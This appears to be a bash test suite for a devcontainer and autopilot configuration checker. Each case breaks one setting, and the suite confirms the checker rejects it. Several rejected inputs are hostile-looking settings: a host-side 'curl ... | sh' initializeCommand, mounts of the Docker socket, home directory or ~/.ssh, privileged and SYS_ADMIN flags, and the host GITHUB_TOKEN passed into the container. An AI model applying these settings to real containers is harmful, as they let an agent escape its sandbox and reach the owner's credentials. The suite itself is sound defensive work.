#!/usr/bin/env bash
# ============================================================
# Tests for .github/scripts/check-autopilot-config.sh (backlog #0-344): on a copy of the files it reads, in a temporary
# directory, each case breaks one of them and the check names what is wrong; the repository's own files pass.
# Run: .github/scripts/test-check-autopilot-config.sh   (also run by .github/workflows/factory-guards.yml)
# ============================================================
set -uo pipefail
SRC=$(cd "$(dirname "$0")/../.." && pwd)
CHECK=$SRC/.github/scripts/check-autopilot-config.sh
WORK=$(mktemp -d)
trap 'rm -rf "$WORK"' EXIT
failures=0
ok()   { echo "  ok: $1"; }
fail() { echo "::error::$1"; failures=$((failures + 1)); }

# fresh <name> — a root holding the files the check reads, as the repository has them.
fresh() {
    R="$WORK/$1"
    mkdir -p "$R/plugins/autopilot/scripts" "$R/.factory" "$R/plugins/autopilot/schemas" "$R/plugins/autopilot/profiles"
    cp "$SRC/plugins/autopilot/scripts/_config.sh" "$R/plugins/autopilot/scripts/"
    cp "$SRC/.factory/autopilot.json" "$SRC/.factory/adapter.json" "$R/.factory/"
    cp "$SRC/plugins/autopilot/schemas/autopilot.schema.json" "$SRC/plugins/autopilot/schemas/profile.schema.json" "$R/plugins/autopilot/schemas/"
    cp -R "$SRC/plugins/autopilot/profiles/spring-boot" "$R/plugins/autopilot/profiles/"
    mkdir -p "$R/plugins/autopilot/workflows" && cp "$SRC/plugins/autopilot/workflows/backlog-autopilot.js" "$R/plugins/autopilot/workflows/"
    mkdir -p "$R/.devcontainer" && cp "$SRC/.devcontainer/devcontainer.json" "$SRC/.devcontainer/Dockerfile" "$R/.devcontainer/"
}
# mounts <ruby expression on the list m> — changes devcontainer.json's mounts (its comments are lost: it is a copy).
mounts() {
    ruby -rjson -e 'f = ARGV[0]; j = JSON.parse(File.read(f)); m = j["mounts"]; j["mounts"] = eval(ARGV[1]); File.write(f, JSON.pretty_generate(j))' \
        "$R/.devcontainer/devcontainer.json" "$1"
}
# shellcheck disable=SC2016 # ${localEnv:HOME} is devcontainer.json's own text, expanded by the devcontainer CLI, not here
export TOKEN='source=${localEnv:HOME}/.local/state/profitbuild-autopilot,target=/run/factory-token,type=bind,readonly'
# change <file under the root> <jq program>
change() { jq "$2" "$R/$1" > "$R/$1.new" && mv "$R/$1.new" "$R/$1"; }
# expect <pass|fail> <name> [text the output must hold]
expect() {
    local want=$1 name=$2 text=${3:-} out rc
    out=$("$CHECK" "$R" 2>&1); rc=$?
    if { [ "$want" = pass ] && [ "$rc" -eq 0 ]; } || { [ "$want" = fail ] && [ "$rc" -ne 0 ]; }; then
        if [ -z "$text" ] || grep -qF -- "$text" <<<"$out"; then ok "$name"; return; fi
    fi
    fail "$name: wanted $want${text:+ naming \"$text\"}, got rc $rc: $out"
}

echo "check-autopilot-config.sh"
fresh repo;          expect pass "the repository's files hold"
fresh missing;       rm "$R/.factory/autopilot.json"; expect fail "no configuration (fail closed)" ".factory/autopilot.json is missing"
fresh invalid;       change .factory/autopilot.json '.version = 2 | .extra = 1'
expect fail "an invalid configuration, each reason named" "unknown field extra"
fresh schema;        change plugins/autopilot/schemas/autopilot.schema.json '.required += ["newField"]'
expect fail "the schema requires a field the validator does not check" "the schema requires"
fresh queue;         change .factory/adapter.json '.queue.files = ["BACKLOG.md"]'
expect fail "the adapter's queue differs" ".queue differs"
fresh protected;     change .factory/adapter.json '.protectedPaths.file = "other.md"'
expect fail "the adapter's protected list differs" ".protectedPaths.file differs"
fresh no-adapter;    rm "$R/.factory/adapter.json"; expect pass "no adapter (a product without the dispatcher) passes"
fresh commands;      change .factory/adapter.json '.gate.command = ["elsewhere/run.sh"]'
expect pass "the adapter's commands are not compared (the gate is the profile's)"
fresh empty;         : > "$R/.factory/autopilot.json"
expect fail "an empty file (no object at all)" "exactly one JSON object, it holds 0"
fresh two;           { cat "$R/.factory/autopilot.json"; cat "$R/.factory/autopilot.json"; } > "$R/two" && mv "$R/two" "$R/.factory/autopilot.json"
expect fail "two objects in one file" "exactly one JSON object, it holds 2"
fresh dupmodule;     change .factory/autopilot.json '.modules += ["shared"]'
expect fail "a module named twice" "modules is not a non-empty list of distinct module names"
fresh sharedunknown; change .factory/autopilot.json '.sharedModules += ["nowhere"]'
expect fail "a shared module that is not a module" "sharedModules is not a list of distinct names of modules"
fresh overlap;       change .factory/autopilot.json '.areas += ["shared"]'
expect fail "a name both a module and an area" "a name is both a module and an area"
fresh labelspace;    change .factory/autopilot.json '.labels.blocked = " blocked"'
expect fail "a label starting with a space" "labels does not name"
fresh dashbranch;    change .factory/autopilot.json '.baseBranch = "--prune"'
expect fail "a base branch git would read as an option" "baseBranch is not a branch name"
fresh dotbranch;     change .factory/autopilot.json '.baseBranch = "a..b"'
expect fail "a base branch with .." "baseBranch is not a branch name"
fresh otherlist;     change .factory/autopilot.json '.protectedPaths.file = "docs/protected.md"'
expect fail "a protected-path file the plugin does not read (#0-372 AC6)" "protectedPaths is not {file: .ai/rules/protected-paths.md}"
fresh humanlabel;   change .factory/autopilot.json '.labels.shadow = "Human:agree"'
expect fail "a label named as the owner's (#0-372 AC10)" "labels names one that starts with human: or holds a comma"
fresh commalabel;   change .factory/autopilot.json '.labels.blocked = "blocked,x"'
expect fail "a label name with a comma (#0-372 AC10)" "labels names one that starts with human: or holds a comma"
fresh nowords;      change plugins/autopilot/profiles/spring-boot/profile.json '.stackWords = ["x", 3]'
expect fail "a profile whose stack words are not all patterns (#0-372 AC5)" "stackWords is not a list of patterns"
# secretScan (backlog #0-156): {command: <a path in the repository>}, nothing else; review round 1 found no negative case.
fresh noscan;        change .factory/autopilot.json 'del(.secretScan)'
expect fail "no secretScan" "missing field secretScan"
fresh scanstring;    change .factory/autopilot.json '.secretScan = ".github/scripts/secret-scan-local.sh"'
expect fail "a secretScan that is not an object" "secretScan is not {command: <a path in the repository>}"
fresh scanextra;     change .factory/autopilot.json '.secretScan.args = ["x"]'
expect fail "a secretScan with another field" "secretScan is not {command: <a path in the repository>}"
fresh scanabs;       change .factory/autopilot.json '.secretScan.command = "/usr/bin/true"'
expect fail "a secretScan command outside the repository (absolute)" "secretScan is not {command: <a path in the repository>}"
fresh scanup;        change .factory/autopilot.json '.secretScan.command = "a/../../x.sh"'
expect fail "a secretScan command with .." "secretScan is not {command: <a path in the repository>}"
fresh scandash;      change .factory/autopilot.json '.secretScan.command = "-x.sh"'
expect fail "a secretScan command git or bash would read as an option" "secretScan is not {command: <a path in the repository>}"
# verifierDomains (backlog #0-358): a host and the start of a path. The other spellings are the plugin's own tests'.
fresh wholehost;     change .factory/autopilot.json '.verifierDomains += ["github.com/"]'
expect fail "a whole host in the verifier's fetch list" "each a host and the start of a path, never a whole host"
fresh hostpath;      change .factory/autopilot.json '.verifierDomains += ["example.org/security-"]'
expect pass "a host and the start of a path in the verifier's fetch list"
fresh noprofile;     change .factory/autopilot.json '.profile = "quarkus"'
expect fail "a profile the plugin does not hold" "plugins/autopilot/profiles/quarkus/profile.json: cannot read it as JSON"
fresh noscript;      rm "$R/plugins/autopilot/profiles/spring-boot/build.sh"
expect fail "a script the profile names that is not there" "names build.sh, which is not a file there"
fresh nopreflight;   change plugins/autopilot/profiles/spring-boot/profile.json 'del(.scripts.preflight)'
expect fail "a profile that does not name the four scripts" "scripts does not name exactly build, paths, compile and preflight"
fresh newdim;        change plugins/autopilot/profiles/spring-boot/profile.json '.dimensions += ["frontend"]'
expect fail "a dimension no reviewer runs for" "dimension frontend is not one the workflow runs a reviewer for"
fresh pschema;       change plugins/autopilot/schemas/profile.schema.json '.properties.scripts.required += ["deploy"]'
expect fail "the profile schema requires a script the check does not" "requires other fields or scripts than this check"
fresh wrongname;     change plugins/autopilot/profiles/spring-boot/profile.json '.name = "spring"'
expect fail "a profile whose name is not its directory's" "its name is not spring-boot"
fresh phooks;        change plugins/autopilot/profiles/spring-boot/profile.json '.hooks = {"Bash": []}'
expect pass "a profile with hooks (backlog #0-346 AC5)" ""
fresh pextra;        change plugins/autopilot/profiles/spring-boot/profile.json '.deploy = "x"'
expect fail "a profile field the schema does not have" "unknown field deploy"
# testPaths (backlog #0-415): required, one non-empty pattern.
fresh notests;       change plugins/autopilot/profiles/spring-boot/profile.json 'del(.testPaths)'
expect fail "a profile with no testPaths" "missing field testPaths"
fresh emptytests;    change plugins/autopilot/profiles/spring-boot/profile.json '.testPaths = ""'
expect fail "a profile whose testPaths is empty" "testPaths is not a pattern"
fresh listtests;     change plugins/autopilot/profiles/spring-boot/profile.json '.testPaths = ["src/test/"]'
expect fail "a profile whose testPaths is not a string" "testPaths is not a pattern"

# 6. The devcontainer's credentials (backlog #0-330 AC1): an allow list of exact texts. The cases are the ways past the
# deny list it replaced (reviews 1 to 3 and the independent review of #0-330's third pull request).
# runargs <ruby expression on the list a> — changes devcontainer.json's runArgs.
runargs() {
    ruby -rjson -e 'f = ARGV[0]; j = JSON.parse(File.read(f)); a = j["runArgs"]; j["runArgs"] = eval(ARGV[1]); File.write(f, JSON.pretty_generate(j))' \
        "$R/.devcontainer/devcontainer.json" "$1"
}
# key <ruby expression> — sets a top-level key of devcontainer.json.
key() {
    ruby -rjson -e 'f = ARGV[0]; j = JSON.parse(File.read(f)); j[ARGV[1]] = eval(ARGV[2]); File.write(f, JSON.pretty_generate(j))' \
        "$R/.devcontainer/devcontainer.json" "$1" "$2"
}
NOT_ALLOWED="which is neither the token nor a named volume"
fresh keydir
# shellcheck disable=SC2016 # ${localEnv:HOME} is devcontainer.json's own text, expanded by the devcontainer CLI, not here
mounts 'm + ["source=${localEnv:HOME}/.config/profitbuild-autopilot,target=/run/key,type=bind,readonly"]'
expect fail "a mount of an app key's directory" "$NOT_ALLOWED"
fresh homedot
# shellcheck disable=SC2016 # as above
mounts 'm + ["source=${localEnv:HOME}/.,target=/h,type=bind,readonly"]'
expect fail "the home directory spelt with /." "$NOT_ALLOWED"
fresh slashes;       mounts 'm + ["source=/Users//someone/.config,target=/c,type=bind"]'
expect fail "a directory spelt with //" "$NOT_ALLOWED"
fresh projects;      mounts 'm + ["source=/Users/someone/projects,target=/p,type=bind"]'
expect fail "the owner's clones (a git hook planted there runs at the owner's next git)" "$NOT_ALLOWED"
fresh socket;        mounts 'm + ["source=/var/run/docker.sock,target=/var/run/docker.sock,type=bind"]'
expect fail "the host's Docker socket" "$NOT_ALLOWED"
fresh upperkeys
# shellcheck disable=SC2016 # as above
mounts 'm + ["Source=${localEnv:HOME},Target=/h,Type=bind"]'
expect fail "keys in upper case, which Docker reads" "$NOT_ALLOWED"
fresh objectform;    mounts 'm + [{"source" => "v", "target" => "/v", "type" => "volume"}]'
expect fail "the object form of a mount" "$NOT_ALLOWED"
fresh volopt;        mounts 'm + ["source=v,target=/v,type=volume,volume-opt=device=/Users/x"]'
expect fail "a volume whose driver options name a host directory" "$NOT_ALLOWED"
fresh volvar
# shellcheck disable=SC2016 # ${devcontainerId} is devcontainer.json's own text
mounts 'm + ["source=cache-${devcontainerId},target=/cache,type=volume"]'
expect fail "a volume whose name holds a variable" "$NOT_ALLOWED"
fresh ghlogin;       mounts 'm + ["source=gh-login,target=/home/dev/.config/gh,type=volume"]'
expect fail "a volume where gh keeps a login (the old bot token)" "where gh would keep a login"
fresh oldpat;        mounts 'm + ["source=incident-platform-gh,target=/home/dev/old,type=volume"]'
expect fail "the old PAT's volume anywhere" "held the classic PAT of the bot"
fresh ghparent;      mounts 'm + ["source=gh,target=/home/dev/.config,type=volume"]'
expect fail "a volume above the place gh keeps a login" "where gh would keep a login"
fresh ghcase;        mounts 'm + ["source=gh,target=/home/dev/.Config/GH,type=volume"]'
expect fail "a volume at the gh login in other letter case" "where gh would keep a login"
fresh ghdot;         mounts 'm + ["source=gh,target=/home/dev/.config/./gh,type=volume"]'
expect fail "a volume target spelt with /./" "$NOT_ALLOWED"
fresh notoken;       mounts 'm - [ENV["TOKEN"]]'
expect fail "no token mount" "mounts the token 0 times, not once"
fresh twotokens;     mounts 'm + [ENV["TOKEN"]]'
expect fail "the token mounted twice" "mounts the token 2 times, not once"
fresh writable;      mounts 'm.map { |x| x == ENV["TOKEN"] ? x.sub(",readonly", "") : x }'
expect fail "a writable token mount" "mounts the token 0 times"
fresh tokenelse;     mounts 'm.map { |x| x == ENV["TOKEN"] ? x.sub("/run/factory-token", "/run/token") : x }'
expect fail "the token mounted at another path" "mounts the token 0 times"
fresh wshome
# shellcheck disable=SC2016 # as above
key workspaceMount '"source=${localEnv:HOME},target=/workspace,type=bind"'
expect fail "a workspaceMount of the home directory" "workspaceMount is"
fresh runv;          runargs 'a + ["-v", "/Users/someone/.ssh:/ssh"]'
expect fail "a -v in runArgs" "host-gateway\", \"-v\""
fresh volfrom;       runargs 'a + ["--volumes-from=other"]'
expect fail "a --volumes-from in runArgs" "host-gateway\", \"--volumes-from=other\""
fresh runmount;      runargs 'a + ["--mount=type=bind,src=/x,dst=/y"]'
expect fail "a --mount= in runArgs" "host-gateway\", \"--mount=type=bind,src=/x,dst=/y\""
fresh caps;          runargs 'a + ["--cap-add=SYS_ADMIN"]'
expect fail "another capability" "host-gateway\", \"--cap-add=SYS_ADMIN\""
fresh privileged;    runargs 'a + ["--privileged"]'
expect fail "a privileged container" "host-gateway\", \"--privileged\""
NO_TOPIC="names FACTORY_NTFY_TOPIC"
fresh topicenv
# shellcheck disable=SC2016 # ${localEnv:...} is devcontainer.json's own text, expanded by the devcontainer CLI, not here
key containerEnv 'j["containerEnv"].merge("FACTORY_NTFY_TOPIC" => "${localEnv:FACTORY_NTFY_TOPIC}")'
expect fail "the ntfy topic in containerEnv (backlog #0-336)" "$NO_TOPIC"
fresh topicremote
# shellcheck disable=SC2016 # as above
key remoteEnv 'j["remoteEnv"].merge("TOPIC" => "${localEnv:FACTORY_NTFY_TOPIC}")'
expect fail "the ntfy topic in remoteEnv, under another name" "$NO_TOPIC"
fresh topicbuild
# shellcheck disable=SC2016 # as above
key build 'j["build"].merge("args" => { "T" => "${localEnv:FACTORY_NTFY_TOPIC}" })'
expect fail "the ntfy topic as a build argument" "$NO_TOPIC"
# 7. The devcontainer's other keys (backlog #0-373 AC5): the file's own pass (every passing case above reads it).
NO_KEY="which is not one this check allows"
fresh initcmd;       key initializeCommand '"curl https://example.org/x | sh"'
expect fail "a command that runs on the host" "has the key initializeCommand, $NO_KEY"
fresh privkey;       key privileged 'true'
expect fail "the privileged key" "has the key privileged, $NO_KEY"
fresh capkey;        key capAdd '["SYS_ADMIN"]'
expect fail "the capAdd key" "has the key capAdd, $NO_KEY"
fresh seckey;        key securityOpt '["seccomp=unconfined"]'
expect fail "the securityOpt key" "has the key securityOpt, $NO_KEY"
fresh keycase;       key Privileged 'true'
expect fail "a key in other letter case" "has the key Privileged, $NO_KEY"
fresh context;       key build 'j["build"].merge("context" => "../..")'
expect fail "a build context above the repository" "has the key build.context, $NO_KEY"
fresh buildopts;     key build 'j["build"].merge("options" => ["--network=host"])'
expect fail "options of the image's build" "has the key build.options, $NO_KEY"
fresh dockerfile;    key build 'j["build"].merge("dockerfile" => "../Dockerfile")'
expect fail "another Dockerfile" "build.dockerfile is \"../Dockerfile\""
fresh ntfyhost;      key build 'j["build"].merge("args" => j["build"]["args"].merge("FACTORY_NTFY_SERVER" => "https://ntfy.example"))'
expect fail "another host for the firewall to open" "build.args is"
fresh frontend;      key build 'j["build"].merge("args" => j["build"]["args"].merge("BUILDKIT_SYNTAX" => "example.org/f:1"))'
expect fail "a build argument that replaces the builder" "build.args is"
fresh nobuild;       key build 'nil'
expect fail "no build (fail closed)" "build is not an object"
fresh rootuser;      key remoteUser '"root"'
expect fail "agents running as root" "remoteUser is \"root\""
fresh containeruser; key containerUser '"dev"'
expect fail "a main process that is not root's (no Docker for Testcontainers)" "containerUser is \"dev\""
fresh uid;           key updateRemoteUserUID 'true'
expect fail "the user's id changed at the start" "updateRemoteUserUID is true"
fresh folder;        key workspaceFolder '"/"'
expect fail "another workspace folder" "workspaceFolder is \"/\""
fresh norunargs;     key runArgs 'nil'
expect fail "no runArgs, so no capability for the firewall" "runArgs is nil"
fresh nofirewall;    key postStartCommand '"true"'
expect fail "a start command that is not the firewall's" "postStartCommand is \"true\""
fresh feature;       key features 'j["features"].merge("ghcr.io/example/features/x:1" => {})'
expect fail "a second feature" "features is"
fresh featureopt;    key features 'j["features"].transform_values { |o| o.merge("version" => "latest") }'
expect fail "another option of the one feature" "features is"
fresh hostenv
# shellcheck disable=SC2016 # as above
key containerEnv 'j["containerEnv"].merge("T" => "${localEnv:GITHUB_TOKEN}")'
expect fail "a value of the host's environment in containerEnv" "uses the variable \${localEnv:GITHUB_TOKEN}"
fresh hostenvdefault
# shellcheck disable=SC2016 # as above
key containerEnv 'j["containerEnv"].merge("T" => "${localEnv:GITHUB_TOKEN:none}")'
expect fail "... with a default" "uses the variable \${localEnv:GITHUB_TOKEN:none}"
fresh hostenvold
# shellcheck disable=SC2016 # as above
key remoteEnv 'j["remoteEnv"].merge("T" => "${env:GITHUB_TOKEN}")'
expect fail "... in the older spelling, in remoteEnv" "uses the variable \${env:GITHUB_TOKEN}"
fresh hostenvbuild
# shellcheck disable=SC2016 # as above
key build 'j["build"].merge("args" => { "T" => "${localEnv:GITHUB_TOKEN}" })'
expect fail "... in a build argument" "uses the variable \${localEnv:GITHUB_TOKEN}"
fresh nodevcontainer; rm "$R/.devcontainer/devcontainer.json"
expect fail "no devcontainer.json (fail closed)" "cannot read .devcontainer/devcontainer.json"
# dockerfile <text> — adds it at the end of the Dockerfile.
dockerfile() { printf '%s\n' "$1" >> "$R/.devcontainer/Dockerfile"; }
HAS_LABEL="Dockerfile has a LABEL"
fresh label;      dockerfile "LABEL devcontainer.metadata='[{\"privileged\":true}]'"
expect fail "an image label that adds a privilege" "$HAS_LABEL"
fresh labelarg;   dockerfile $'ARG K=devcontainer\n  label ${K}.metadata=x'
expect fail "... its name put together, in small letters" "$HAS_LABEL"
fresh labelsplit; dockerfile $'LAB\\\n# a comment\nEL devcontainer.metadata=x'
expect fail "... split over lines" "$HAS_LABEL"
fresh labelafter; dockerfile $'# a comment ends in \\\nLABEL devcontainer.metadata=x'
expect fail "... after a comment that ends in a backslash" "$HAS_LABEL"
fresh labeltick;  dockerfile $'RUN echo `date`\nLABEL devcontainer.metadata=x'
expect fail "... after a command that ends in a backtick" "$HAS_LABEL"
fresh labelescape; dockerfile $'LAB`\nEL devcontainer.metadata=x'
expect fail "... split by the other escape character" "$HAS_LABEL"
fresh labelword;  dockerfile $'# LABEL is not used here\nRUN echo LABEL'
expect pass "the word in a comment or a command"
fresh nodockerfile; rm "$R/.devcontainer/Dockerfile"
expect fail "no Dockerfile (fail closed)" "$HAS_LABEL, or cannot be read"

if [ "$failures" -gt 0 ]; then echo "$failures check-autopilot-config case(s) failed."; exit 1; fi
echo "All check-autopilot-config cases passed."
